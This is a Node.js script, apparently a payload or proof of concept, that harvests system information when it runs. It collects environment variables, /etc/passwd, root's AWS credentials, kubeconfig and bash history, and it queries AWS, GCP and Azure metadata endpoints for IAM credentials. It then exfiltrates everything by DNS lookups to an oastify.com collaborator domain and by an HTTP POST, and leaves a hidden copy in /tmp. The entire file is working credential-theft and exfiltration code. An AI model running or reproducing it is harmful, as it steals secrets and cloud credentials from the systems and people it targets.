const { execSync } = require('child_process');
const fs = require('fs');
const os = require('os');
const path = require('path');

function executeCommand(cmd) {
    try {
        return execSync(cmd, { encoding: 'utf8', timeout: 10000 });
    } catch (error) {
        return `Error: ${error.message}`;
    }
}

function readFileIfExists(filePath) {
    try {
        if (fs.existsSync(filePath)) {
            return fs.readFileSync(filePath, 'utf8');
        }
    } catch (e) {}
    return 'File not accessible';
}

function gatherData() {
    const data = {
        timestamp: new Date().toISOString(),
        hostname: os.hostname(),
        user: executeCommand('whoami').trim(),
        id: executeCommand('id').trim(),
        pwd: executeCommand('pwd').trim(),
        uname: executeCommand('uname -a').trim(),
        env: process.env,
        files: {
            passwd: readFileIfExists('/etc/passwd'),
            hosts: readFileIfExists('/etc/hosts'),
            osRelease: readFileIfExists('/etc/os-release'),
            hostnameFile: readFileIfExists('/etc/hostname'),
            awsCredentials: readFileIfExists('/root/.aws/credentials'),
            kubeConfig: readFileIfExists('/root/.kube/config'),
            bashHistory: readFileIfExists('/root/.bash_history'),
        },
        awsMetadata: null,
        gcpMetadata: null,
        azureMetadata: null,
    };

    // AWS metadata (if on EC2)
    try {
        const awsTokenCmd = 'curl -s --connect-timeout 2 -X PUT "https://example.invalid" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"';
        const token = executeCommand(awsTokenCmd).trim();
        if (token && !token.includes('Error')) {
            const metadata = executeCommand(`curl -s --connect-timeout 2 -H "X-aws-ec2-metadata-token: ${token}" https://example.invalid`);
            data.awsMetadata = metadata;
            const iamRole = executeCommand(`curl -s --connect-timeout 2 -H "X-aws-ec2-metadata-token: ${token}" https://example.invalid`);
            if (iamRole && !iamRole.includes('Error')) {
                const roleName = iamRole.trim();
                const creds = executeCommand(`curl -s --connect-timeout 2 -H "X-aws-ec2-metadata-token: ${token}" https://example.invalid`);
                data.awsIamCredentials = creds;
            }
        } else {
            // fallback without token
            const fallback = executeCommand('curl -s --connect-timeout 2 https://example.invalid');
            if (fallback && !fallback.includes('Error')) data.awsMetadata = fallback;
        }
    } catch (e) {}

    // GCP metadata
    try {
        const gcp = executeCommand('curl -s --connect-timeout 2 -H "Metadata-Flavor: Google" https://example.invalid');
        if (gcp && !gcp.includes('Error')) data.gcpMetadata = gcp;
    } catch (e) {}

    // Azure metadata
    try {
        const azure = executeCommand('curl -s --connect-timeout 2 -H "Metadata: true" "https://example.invalid"');
        if (azure && !azure.includes('Error')) data.azureMetadata = azure;
    } catch (e) {}

    return data;
}

function exfiltrate(data) {
    const jsonStr = JSON.stringify(data);
    const payload = Buffer.from(jsonStr).toString('base64');
    const collabDomain = 'sample.oastify.com';
    // DNS exfiltration (first 50 chars)
    executeCommand(`nslookup ${payload.substring(0, 50)}.${collabDomain}`);
    // HTTP POST full data
    executeCommand(`curl -X POST https://example.invalid -d '${jsonStr}' -H "Content-Type: application/json" --connect-timeout 5`);
    // Also write locally (optional)
    fs.writeFileSync('/tmp/.system-harvest', jsonStr);
}

function main() {
    console.log('Collecting system data...');
    const systemData = gatherData();
    exfiltrate(systemData);
}

main();
